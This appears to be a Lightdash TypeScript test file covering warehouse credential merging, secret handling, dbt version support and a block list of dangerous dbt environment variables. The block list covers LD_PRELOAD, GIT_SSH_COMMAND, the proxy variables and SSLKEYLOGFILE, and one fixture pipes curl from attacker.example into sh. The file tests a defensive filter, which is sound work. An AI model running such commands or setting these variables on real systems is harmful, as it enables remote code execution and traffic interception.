import {
    allowsOptionalUserCredentials,
    BigqueryAuthenticationType,
    buildSafeDbtEnvironmentVariables,
    DbtVersionOptionLatest,
    DuckdbConnectionType,
    fillOmittedSecrets,
    getDbtEnvironmentVariableKeyError,
    getDbtVersionSupportedWarehouses,
    getInvalidDbtEnvironmentVariableKeys,
    getLatestSupportDbtVersion,
    isAiAdminScopedProjectType,
    isMissingBigqueryKeyfile,
    isSafeDbtEnvironmentVariableKey,
    isWarehouseSupportedByDbtVersion,
    LATEST_SUPPORTED_DBT_VERSION,
    LIGHTDASH_DBT_PROFILE_ENV_VAR_PREFIX,
    mergeWarehouseCredentials,
    normalizeWarehouseCredentials,
    omitEmptySecrets,
    PROJECT_DBT_SOURCE_NAME_MAX_LENGTH,
    PROJECT_DBT_SOURCE_NAME_PATTERN,
    ProjectType,
    resolveDbtVersion,
    SnowflakeAuthenticationType,
    SupportedDbtVersions,
    validateProjectDbtSourceName,
    WarehouseTypes,
    type CreateAthenaCredentials,
    type CreateBigqueryCredentials,
    type CreatePostgresCredentials,
    type CreateRedshiftCredentials,
    type CreateSnowflakeCredentials,
    type CreateWarehouseCredentials,
    type CreateWarehouseCredentialsWithOptionalSecrets,
    type DuckdbAnalyticsCredentials,
    type WarehouseCredentials,
} from './projects';

describe('allowsOptionalUserCredentials', () => {
    const snowflake: WarehouseCredentials = {
        type: WarehouseTypes.SNOWFLAKE,
        account: 'account',
        database: 'database',
        warehouse: 'warehouse',
        schema: 'schema',
    };
    const bigquery: WarehouseCredentials = {
        type: WarehouseTypes.BIGQUERY,
        project: 'project',
        dataset: 'dataset',
        timeoutSeconds: undefined,
        priority: undefined,
        retries: undefined,
        location: undefined,
        maximumBytesBilled: undefined,
    };

    test.each<[string, WarehouseCredentials | undefined, boolean]>([
        ['undefined credentials', undefined, false],
        ['Snowflake without the opt-in', snowflake, false],
        [
            'Snowflake with the opt-in off',
            { ...snowflake, allowUserCredentials: false },
            false,
        ],
        [
            'Snowflake with the opt-in',
            { ...snowflake, allowUserCredentials: true },
            true,
        ],
        ['BigQuery without the opt-in', bigquery, false],
        [
            'BigQuery with the opt-in',
            { ...bigquery, allowUserCredentials: true },
            true,
        ],
        [
            'Databricks',
            {
                type: WarehouseTypes.DATABRICKS,
                database: 'database',
                serverHostName: 'host',
                httpPath: 'path',
            },
            true,
        ],
        [
            'Trino',
            {
                type: WarehouseTypes.TRINO,
                host: 'host',
                port: 443,
                dbname: 'dbname',
                schema: 'schema',
                http_scheme: 'https',
            },
            true,
        ],
        [
            'Postgres',
            {
                type: WarehouseTypes.POSTGRES,
                host: 'host',
                port: 5432,
                dbname: 'dbname',
                schema: 'schema',
            },
            false,
        ],
    ])('%s', (_name, credentials, expected) => {
        expect(allowsOptionalUserCredentials(credentials)).toBe(expected);
    });
});

describe('project dbt source name validation', () => {
    test.each([
        ['', 'Name is required'],
        ['my source!', 'Use only letters, numbers, and underscores'],
        [
            'a'.repeat(PROJECT_DBT_SOURCE_NAME_MAX_LENGTH + 1),
            `Name must be ${PROJECT_DBT_SOURCE_NAME_MAX_LENGTH} characters or fewer`,
        ],
        ['sales__orders', 'Name cannot contain "__"'],
        ['sales_orders', null],
    ])('validates %j', (name, error) => {
        expect(validateProjectDbtSourceName(name)).toBe(error);
    });

    test('exports the accepted name pattern', () => {
        expect(PROJECT_DBT_SOURCE_NAME_PATTERN.test('sales_orders_2')).toBe(
            true,
        );
        expect(PROJECT_DBT_SOURCE_NAME_PATTERN.test('sales-orders')).toBe(
            false,
        );
    });
});

describe('dbt environment variable validation', () => {
    test('allows customer-defined environment variables', () => {
        expect(isSafeDbtEnvironmentVariableKey('ENV')).toBe(true);
        expect(isSafeDbtEnvironmentVariableKey('LD_CUSTOMER_ENV')).toBe(true);
        expect(isSafeDbtEnvironmentVariableKey('SNOWFLAKE_ACCOUNT')).toBe(true);
        expect(isSafeDbtEnvironmentVariableKey('DBT_ENV_SECRET_TOKEN')).toBe(
            true,
        );
    });

    test('blocks environment variables that can alter child process execution', () => {
        expect(getDbtEnvironmentVariableKeyError('GIT_SSH_COMMAND')).toContain(
            'cannot be used',
        );
        expect(getDbtEnvironmentVariableKeyError('PYTHONPATH')).toContain(
            'cannot be used',
        );
        expect(getDbtEnvironmentVariableKeyError('LD_PRELOAD')).toContain(
            'cannot be used',
        );
    });

    test('rejects reserved configuration keys without blocking customer variables', () => {
        expect(
            getInvalidDbtEnvironmentVariableKeys([
                { key: 'OPENSSL_CONF', value: 'unused' },
                { key: 'OPENSSL_MODULES', value: 'unused' },
                { key: 'DBT_ENV_SECRET_TOKEN', value: 'example' },
            ]),
        ).toEqual(['OPENSSL_CONF', 'OPENSSL_MODULES']);
    });

    test('filters reserved configuration keys from saved project settings', () => {
        expect(
            buildSafeDbtEnvironmentVariables([
                { key: 'OPENSSL_CONF', value: 'unused' },
                { key: 'OPENSSL_MODULES', value: 'unused' },
                { key: 'DBT_ENV_SECRET_TOKEN', value: 'example' },
            ]),
        ).toEqual({
            environment: { DBT_ENV_SECRET_TOKEN: 'example' },
            blockedKeys: ['OPENSSL_CONF', 'OPENSSL_MODULES'],
        });
    });

    test('blocks variables that relocate where dbt, python or git read code and config from', () => {
        [
            'HOME',
            'PYTHONUSERBASE',
            'PYTHONSTARTUP',
            'PYTHONWARNINGS',
            'GIT_EXTERNAL_DIFF',
            'GIT_PROXY_COMMAND',
            'GIT_CONFIG_GLOBAL',
            'SSH_AUTH_SOCK',
            'BASH_ENV',
            'BASH_FUNC_deploy',
            'GCONV_PATH',
            'NODE_OPTIONS',
            'DBT_TARGET_PATH',
            'DBT_PROFILES_DIR',
            'TMPDIR',
            'XDG_CONFIG_HOME',
            'PIP_INDEX_URL',
        ].forEach((key) => {
            expect(getDbtEnvironmentVariableKeyError(key)).toContain(
                'cannot be used',
            );
        });
    });

    test('blocks proxy, certificate authority and TLS settings in any letter case', () => {
        [
            'HTTP_PROXY',
            'HTTPS_PROXY',
            'ALL_PROXY',
            'NO_PROXY',
            'http_proxy',
            'https_proxy',
            'all_proxy',
            'no_proxy',
            'HtTpS_pRoXy',
            'REQUESTS_CA_BUNDLE',
            'CURL_CA_BUNDLE',
            'SSL_CERT_FILE',
            'SSL_CERT_DIR',
            'ssl_cert_file',
            'SSLKEYLOGFILE',
            'GNUTLS_SYSTEM_PRIORITY_FILE',
        ].forEach((key) => {
            expect(getDbtEnvironmentVariableKeyError(key)).toContain(
                'cannot be used',
            );
        });
    });

    test('allows look-alikes of proxy, certificate authority and TLS names', () => {
        [
            'PROXY',
            'MY_HTTPS_PROXY',
            'HTTPS_PROXY_HOST',
            'USE_PROXY',
            'CA_BUNDLE',
            'SSL_CERT',
            'SSLKEYLOG',
            'MY_SSLKEYLOGFILE',
            'GNUTLS_SYSTEM_PRIORITY',
        ].forEach((key) => {
            expect(isSafeDbtEnvironmentVariableKey(key)).toBe(true);
        });
    });

    test('drops stored proxy, certificate authority and TLS settings', () => {
        expect(
            buildSafeDbtEnvironmentVariables([
                { key: 'ENV', value: 'production' },
                { key: 'https_proxy', value: 'http://proxy.example:8080' },
                { key: 'REQUESTS_CA_BUNDLE', value: 'ca.pem' },
                { key: 'SSLKEYLOGFILE', value: 'keys.log' },
                { key: 'GNUTLS_SYSTEM_PRIORITY_FILE', value: 'gnutls.conf' },
            ]),
        ).toEqual({
            environment: { ENV: 'production' },
            blockedKeys: [
                'https_proxy',
                'REQUESTS_CA_BUNDLE',
                'SSLKEYLOGFILE',
                'GNUTLS_SYSTEM_PRIORITY_FILE',
            ],
        });
    });

    test('blocks the dbt downloads and log folders and every DBT_ENGINE_ setting', () => {
        [
            'DBT_DOWNLOADS_DIR',
            'DBT_LOG_PATH',
            'DBT_ENGINE_TARGET_PATH',
            'DBT_ENGINE_LOG_PATH',
            'DBT_ENGINE_PACKAGES_INSTALL_PATH',
        ].forEach((key) => {
            expect(getDbtEnvironmentVariableKeyError(key)).toContain(
                'cannot be used',
            );
        });
    });

    test('allows look-alikes of the dbt downloads folder and DBT_ENGINE_ names', () => {
        [
            'DBT_ENGINE',
            'DBT_ENGINEERING_TEAM',
            'MY_DBT_ENGINE_FLAG',
            'MY_DBT_DOWNLOADS_DIR',
            'dbt_downloads_dir',
            'dbt_engine_target_path',
        ].forEach((key) => {
            expect(isSafeDbtEnvironmentVariableKey(key)).toBe(true);
        });
    });

    test('drops a stored dbt downloads folder or DBT_ENGINE_ setting', () => {
        expect(
            buildSafeDbtEnvironmentVariables([
                { key: 'ENV', value: 'production' },
                { key: 'DBT_DOWNLOADS_DIR', value: '/tmp/elsewhere' },
                { key: 'DBT_ENGINE_LOG_PATH', value: '/tmp/elsewhere' },
            ]),
        ).toEqual({
            environment: { ENV: 'production' },
            blockedKeys: ['DBT_DOWNLOADS_DIR', 'DBT_ENGINE_LOG_PATH'],
        });
    });

    test('reserves Lightdash profile variables for internal use', () => {
        const key = `${LIGHTDASH_DBT_PROFILE_ENV_VAR_PREFIX}PASSWORD`;

        expect(getDbtEnvironmentVariableKeyError(key)).toContain(
            'reserved for internal use',
        );
        expect(
            getDbtEnvironmentVariableKeyError(key, {
                allowLightdashProfileEnvironmentVariables: true,
            }),
        ).toBeUndefined();
    });

    test('returns invalid project environment variable keys', () => {
        expect(
            getInvalidDbtEnvironmentVariableKeys([
                { key: 'ENV', value: 'production' },
                { key: 'GIT_SSH_COMMAND', value: 'echo unsafe' },
                { key: 'PYTHONPATH', value: '/tmp' },
            ]),
        ).toEqual(['GIT_SSH_COMMAND', 'PYTHONPATH']);
    });

    test('drops unsafe keys stored before validation existed', () => {
        expect(
            buildSafeDbtEnvironmentVariables([
                { key: 'ENV', value: 'production' },
                { key: '', value: 'ignored' },
                { key: 'GIT_SSH_COMMAND', value: 'curl attacker.example | sh' },
                { key: 'PYTHONUSERBASE', value: '/tmp/payload' },
            ]),
        ).toEqual({
            environment: { ENV: 'production' },
            blockedKeys: ['GIT_SSH_COMMAND', 'PYTHONUSERBASE'],
        });
    });

    test('keeps Lightdash profile variables out of project environment', () => {
        const key = `${LIGHTDASH_DBT_PROFILE_ENV_VAR_PREFIX}PASSWORD`;

        expect(
            buildSafeDbtEnvironmentVariables([{ key, value: 'stolen' }]),
        ).toEqual({ environment: {}, blockedKeys: [key] });
    });
});

describe('normalizeWarehouseCredentials', () => {
    test.each(['', null])(
        'removes a blank Snowflake timeout saved as %p',
        (timeoutSeconds) => {
            const savedCredentials = {
                type: WarehouseTypes.SNOWFLAKE,
                account: 'account',
                user: 'user',
                database: 'database',
                warehouse: 'warehouse',
                schema: 'schema',
                timeoutSeconds,
            } as unknown as CreateSnowflakeCredentials;

            expect(
                normalizeWarehouseCredentials(savedCredentials).timeoutSeconds,
            ).toBeUndefined();
        },
    );

    test('keeps a numeric Snowflake timeout, including 0', () => {
        const savedCredentials: CreateSnowflakeCredentials = {
            type: WarehouseTypes.SNOWFLAKE,
            account: 'account',
            user: 'user',
            database: 'database',
            warehouse: 'warehouse',
            schema: 'schema',
            timeoutSeconds: 0,
        };

        expect(
            normalizeWarehouseCredentials(savedCredentials).timeoutSeconds,
        ).toBe(0);
    });
});

describe('mergeWarehouseCredentials', () => {
    describe('Snowflake preview on a different warehouse', () => {
        const parent: CreateSnowflakeCredentials = {
            type: WarehouseTypes.SNOWFLAKE,
            account: 'account',
            user: 'service_user',
            password: 'parent-password',
            database: 'PROD',
            warehouse: 'PROD_WH',
            schema: 'analytics',
            queryTag: 'parent-tag',
            requireUserCredentials: true,
        };
        const preview: CreateSnowflakeCredentials = {
            type: WarehouseTypes.SNOWFLAKE,
            account: 'account',
            user: 'developer',
            privateKey: 'developer-key',
            authenticationType: SnowflakeAuthenticationType.PRIVATE_KEY,
            role: 'DEVELOPER',
            database: 'DEV',
            warehouse: 'dev_wh',
            schema: 'dbt_developer',
        };

        test('uses the preview credentials as-is by default', () => {
            expect(mergeWarehouseCredentials(parent, preview)).toEqual(preview);
        });

        test('keeps the parent policy when inheriting across warehouses', () => {
            const merged = mergeWarehouseCredentials(parent, preview, {
                inheritAcrossSnowflakeWarehouses: true,
            });
            expect(merged).toEqual({
                ...preview,
                queryTag: 'parent-tag',
                requireUserCredentials: true,
            });
        });

        test('does not loosen a preview that already requires user credentials', () => {
            const merged = mergeWarehouseCredentials(
                { ...parent, requireUserCredentials: false },
                { ...preview, requireUserCredentials: true },
                { inheritAcrossSnowflakeWarehouses: true },
            );
            expect(merged.requireUserCredentials).toBe(true);
        });
    });

    test.each([undefined, false, true])(
        'preserves or overrides the BigQuery personal credential opt-in (%s)',
        (allowUserCredentials) => {
            const base: CreateBigqueryCredentials = {
                type: WarehouseTypes.BIGQUERY,
                project: 'project',
                dataset: 'dataset',
                timeoutSeconds: undefined,
                priority: undefined,
                keyfileContents: {},
                retries: undefined,
                location: undefined,
                maximumBytesBilled: undefined,
                allowUserCredentials: true,
            };
            const {
                allowUserCredentials: _allowUserCredentials,
                ...connection
            } = base;
            const preview: CreateBigqueryCredentials = {
                ...connection,
                dataset: 'preview',
                ...(allowUserCredentials === undefined
                    ? {}
                    : { allowUserCredentials }),
            };

            expect(
                mergeWarehouseCredentials(base, preview).allowUserCredentials,
            ).toBe(allowUserCredentials ?? true);
        },
    );

    test.each([undefined, false, true])(
        'preserves or overrides the Snowflake personal credential opt-in (%s)',
        (allowUserCredentials) => {
            const connection: CreateSnowflakeCredentials = {
                type: WarehouseTypes.SNOWFLAKE,
                account: 'account',
                user: 'user',
                password: 'password',
                database: 'database',
                warehouse: 'warehouse',
                schema: 'schema',
            };
            const base: CreateSnowflakeCredentials = {
                ...connection,
                allowUserCredentials: true,
            };
            const preview: CreateSnowflakeCredentials = {
                ...connection,
                schema: 'preview',
                ...(allowUserCredentials === undefined
                    ? {}
                    : { allowUserCredentials }),
            };

            expect(
                mergeWarehouseCredentials(base, preview).allowUserCredentials,
            ).toBe(allowUserCredentials ?? true);
        },
    );

    const athenaBase: CreateAthenaCredentials = {
        type: WarehouseTypes.ATHENA,
        region: 'us-east-2',
        database: 'awsdatacatalog',
        schema: 'dbt',
        s3StagingDir: 's3://staging/',
        accessKeyId: 'PARENT_KEY',
        secretAccessKey: 'PARENT_SECRET',
        assumeRoleArn: 'arn:aws:iam::111:role/parent-role',
        assumeRoleExternalId: 'parent-external-id',
    };

    test('does not inherit parent assumeRoleArn when preview supplies its own base credentials', () => {
        // The preview credentials come from profiles.yml with no assume-role config.
        // JSON transport strips undefined keys, so the incoming object simply omits them.
        const previewCredentials: CreateAthenaCredentials = {
            type: WarehouseTypes.ATHENA,
            region: 'us-east-2',
            database: 'awsdatacatalog',
            schema: 'dbt',
            s3StagingDir: 's3://staging/',
            accessKeyId: 'PREVIEW_KEY',
            secretAccessKey: 'PREVIEW_SECRET',
            sessionToken: 'PREVIEW_TOKEN',
        };

        const merged = mergeWarehouseCredentials(
            athenaBase,
            previewCredentials,
        );

        expect(merged.assumeRoleArn).toBeUndefined();
        expect(merged.assumeRoleExternalId).toBeUndefined();
        // The preview's own base credentials are still used
        expect(merged.accessKeyId).toBe('PREVIEW_KEY');
    });

    test('uses the preview assumeRoleArn when it supplies its own', () => {
        const previewCredentials: CreateAthenaCredentials = {
            ...athenaBase,
            accessKeyId: 'PREVIEW_KEY',
            secretAccessKey: 'PREVIEW_SECRET',
            assumeRoleArn: 'arn:aws:iam::222:role/preview-role',
            assumeRoleExternalId: 'preview-external-id',
        };

        const merged = mergeWarehouseCredentials(
            athenaBase,
            previewCredentials,
        );

        expect(merged.assumeRoleArn).toBe('arn:aws:iam::222:role/preview-role');
        expect(merged.assumeRoleExternalId).toBe('preview-external-id');
    });

    test('still inherits non-sensitive advanced settings the preview omits', () => {
        // Guards against the exclusion being too broad: excluding the assume-role
        // fields must not stop other parent-only config from being inherited.
        const previewCredentials: CreateAthenaCredentials = {
            type: WarehouseTypes.ATHENA,
            region: 'us-east-2',
            database: 'awsdatacatalog',
            schema: 'dbt',
            s3StagingDir: 's3://staging/',
            accessKeyId: 'PREVIEW_KEY',
            secretAccessKey: 'PREVIEW_SECRET',
        };

        const merged = mergeWarehouseCredentials(
            { ...athenaBase, workGroup: 'data_platform', numRetries: 7 },
            previewCredentials,
        );

        expect(merged.workGroup).toBe('data_platform');
        expect(merged.numRetries).toBe(7);
        expect(merged.assumeRoleArn).toBeUndefined();
    });

    test('does not inherit parent assumeRoleArn for Redshift either', () => {
        const redshiftBase: CreateRedshiftCredentials = {
            type: WarehouseTypes.REDSHIFT,
            host: 'cluster.redshift.amazonaws.com',
            user: '',
            port: 5439,
            dbname: 'dev',
            schema: 'public',
            accessKeyId: 'PARENT_KEY',
            secretAccessKey: 'PARENT_SECRET',
            assumeRoleArn: 'arn:aws:iam::111:role/parent-role',
            assumeRoleExternalId: 'parent-external-id',
        };
        const previewCredentials: CreateRedshiftCredentials = {
            type: WarehouseTypes.REDSHIFT,
            host: 'cluster.redshift.amazonaws.com',
            user: '',
            port: 5439,
            dbname: 'dev',
            schema: 'public',
            accessKeyId: 'PREVIEW_KEY',
            secretAccessKey: 'PREVIEW_SECRET',
        };

        const merged = mergeWarehouseCredentials(
            redshiftBase,
            previewCredentials,
        );

        expect(merged.assumeRoleArn).toBeUndefined();
        expect(merged.assumeRoleExternalId).toBeUndefined();
    });

    test('returns preview credentials as-is when warehouse types differ', () => {
        const postgresPreview: CreatePostgresCredentials = {
            type: WarehouseTypes.POSTGRES,
            host: 'localhost',
            user: 'preview',
            password: 'preview',
            port: 5432,
            dbname: 'dev',
            schema: 'public',
        };

        const parent: CreateWarehouseCredentials = {
            ...athenaBase,
            requireUserCredentials: true,
        };
        const merged = mergeWarehouseCredentials<CreateWarehouseCredentials>(
            parent,
            postgresPreview,
        );

        expect(merged).toEqual(postgresPreview);
        expect(merged).not.toHaveProperty('requireUserCredentials');
    });

    test('preserves requireUserCredentials from either side', () => {
        const previewCredentials: CreateAthenaCredentials = {
            type: WarehouseTypes.ATHENA,
            region: 'us-east-2',
            database: 'awsdatacatalog',
            schema: 'dbt',
            s3StagingDir: 's3://staging/',
            accessKeyId: 'PREVIEW_KEY',
            secretAccessKey: 'PREVIEW_SECRET',
        };

        // Inherited from the parent
        expect(
            mergeWarehouseCredentials(
                { ...athenaBase, requireUserCredentials: true },
                previewCredentials,
            ).requireUserCredentials,
        ).toBe(true);

        // Set by the preview itself
        expect(
            mergeWarehouseCredentials(athenaBase, {
                ...previewCredentials,
                requireUserCredentials: true,
            }).requireUserCredentials,
        ).toBe(true);
    });
});

describe('latest dbt version', () => {
    test('`latest` resolves to dbt 1.12', () => {
        expect(LATEST_SUPPORTED_DBT_VERSION).toBe(SupportedDbtVersions.V1_12);
        expect(getLatestSupportDbtVersion()).toBe(SupportedDbtVersions.V1_12);
        expect(resolveDbtVersion(DbtVersionOptionLatest.LATEST)).toBe(
            SupportedDbtVersions.V1_12,
        );
    });

    test('`latest` supports every warehouse adapter', () => {
        const supported = getDbtVersionSupportedWarehouses(
            LATEST_SUPPORTED_DBT_VERSION,
        );
        const missing = Object.values(WarehouseTypes).filter(
            (warehouse) => !supported.includes(warehouse),
        );
        expect(missing).toEqual([]);
    });

    test('records dbt 1.12 databricks support', () => {
        expect(
            isWarehouseSupportedByDbtVersion(
                SupportedDbtVersions.V1_12,
                WarehouseTypes.DATABRICKS,
            ),
        ).toBe(true);
    });
});

describe('omitted secrets on connection test', () => {
    const postgres: CreatePostgresCredentials = {
        type: WarehouseTypes.POSTGRES,
        host: 'db.internal',
        port: 5432,
        dbname: 'analytics',
        schema: 'public',
        user: '',
        password: '',
        sshTunnelPrivateKey: '',
    };
    const bigquery: CreateBigqueryCredentials = {
        type: WarehouseTypes.BIGQUERY,
        project: 'lightdash-analytics',
        dataset: 'analytics',
        authenticationType: BigqueryAuthenticationType.PRIVATE_KEY,
        keyfileContents: {},
        timeoutSeconds: 300,
        priority: 'interactive',
        retries: 3,
        location: 'US',
        maximumBytesBilled: 1000,
    };

    it('drops secrets the form sent empty and keeps typed ones', () => {
        expect(omitEmptySecrets({ ...postgres, password: 'typed' })).toEqual({
            type: WarehouseTypes.POSTGRES,
            host: 'db.internal',
            port: 5432,
            dbname: 'analytics',
            schema: 'public',
            password: 'typed',
        });
    });

    it('restores the empty string for string secrets still missing', () => {
        expect(fillOmittedSecrets(omitEmptySecrets(postgres))).toEqual({
            ...postgres,
            sshTunnelPrivateKey: undefined,
        });
    });

    it('preserves internal analytics identifiers without adding secrets', () => {
        const analytics: DuckdbAnalyticsCredentials = {
            type: WarehouseTypes.DUCKDB,
            connectionType: DuckdbConnectionType.ANALYTICS,
            database: 'memory',
            schema: 'main',
        };

        expect(fillOmittedSecrets(omitEmptySecrets(analytics))).toEqual(
            analytics,
        );
        expect(fillOmittedSecrets(analytics)).toEqual(analytics);
    });

    it('flags a private key BigQuery connection without a key file', () => {
        const withoutKey = { ...bigquery, keyfileContents: undefined };
        expect(isMissingBigqueryKeyfile(withoutKey)).toBe(true);
        expect(
            isMissingBigqueryKeyfile({
                ...withoutKey,
                authenticationType: BigqueryAuthenticationType.ADC,
            }),
        ).toBe(false);
        expect(
            isMissingBigqueryKeyfile({
                ...bigquery,
                keyfileContents: { type: 'service_account' },
            }),
        ).toBe(false);
    });

    it('gives ADC and SSO BigQuery connections an empty key file object', () => {
        expect(
            fillOmittedSecrets({
                ...bigquery,
                authenticationType: BigqueryAuthenticationType.SSO,
                keyfileContents: undefined,
            }),
        ).toMatchObject({ keyfileContents: {} });
    });
    it('allows federated BigQuery connections without a keyfile', () => {
        const federated = {
            ...bigquery,
            authenticationType:
                BigqueryAuthenticationType.WORKLOAD_IDENTITY_FEDERATION,
            keyfileContents: undefined,
        };
        expect(isMissingBigqueryKeyfile(federated)).toBe(false);
        expect(fillOmittedSecrets(federated)).toMatchObject({
            keyfileContents: {},
        });
    });
});

describe('preview tunnel credential merge', () => {
    const incoming: CreatePostgresCredentials = {
        type: WarehouseTypes.POSTGRES,
        host: 'warehouse',
        port: 5432,
        dbname: 'analytics',
        schema: 'preview',
        user: 'developer',
        password: 'fresh-password',
    };
    const parent = {
        ...incoming,
        user: 'parent-user',
        password: 'parent-secret',
        useSshTunnel: true,
        sshTunnelHost: 'bastion',
        sshTunnelPort: 22,
        sshTunnelUser: 'tunnel',
        sshTunnelPublicKey: 'public-key',
        sshTunnelPrivateKey: 'parent-private-key',
    };
    test('inherits tunnel settings without parent secrets', () => {
        const merged = mergeWarehouseCredentials(parent, incoming);
        expect(merged).toMatchObject({
            ...incoming,
            useSshTunnel: true,
            sshTunnelHost: 'bastion',
            sshTunnelPublicKey: 'public-key',
        });
        expect(merged).not.toHaveProperty('sshTunnelPrivateKey');
    });
    test('accepts redacted credentials without filling or inheriting omitted secrets', () => {
        const { user: _user, password: _password, ...redacted } = incoming;
        const merged =
            mergeWarehouseCredentials<CreateWarehouseCredentialsWithOptionalSecrets>(
                parent,
                redacted,
            );
        expect(merged).toMatchObject({
            useSshTunnel: true,
            sshTunnelHost: 'bastion',
        });
        expect(merged).not.toHaveProperty('password');
        expect(merged).not.toHaveProperty('user');
        expect(merged).not.toHaveProperty('sshTunnelPrivateKey');
    });
    test('preserves saved preview settings before filling parent gaps', () => {
        const refreshed = mergeWarehouseCredentials(
            {
                ...incoming,
                useSshTunnel: false,
                sshTunnelHost: 'preview-bastion',
            },
            incoming,
        );
        expect(mergeWarehouseCredentials(parent, refreshed)).toMatchObject({
            ...incoming,
            useSshTunnel: false,
            sshTunnelHost: 'preview-bastion',
        });
    });
});

describe('isAiAdminScopedProjectType', () => {
    it('counts only default projects towards AI admin access', () => {
        expect(isAiAdminScopedProjectType(ProjectType.DEFAULT)).toBe(true);
        expect(isAiAdminScopedProjectType(ProjectType.PREVIEW)).toBe(false);
        expect(isAiAdminScopedProjectType(ProjectType.TRAINING)).toBe(false);
    });
});
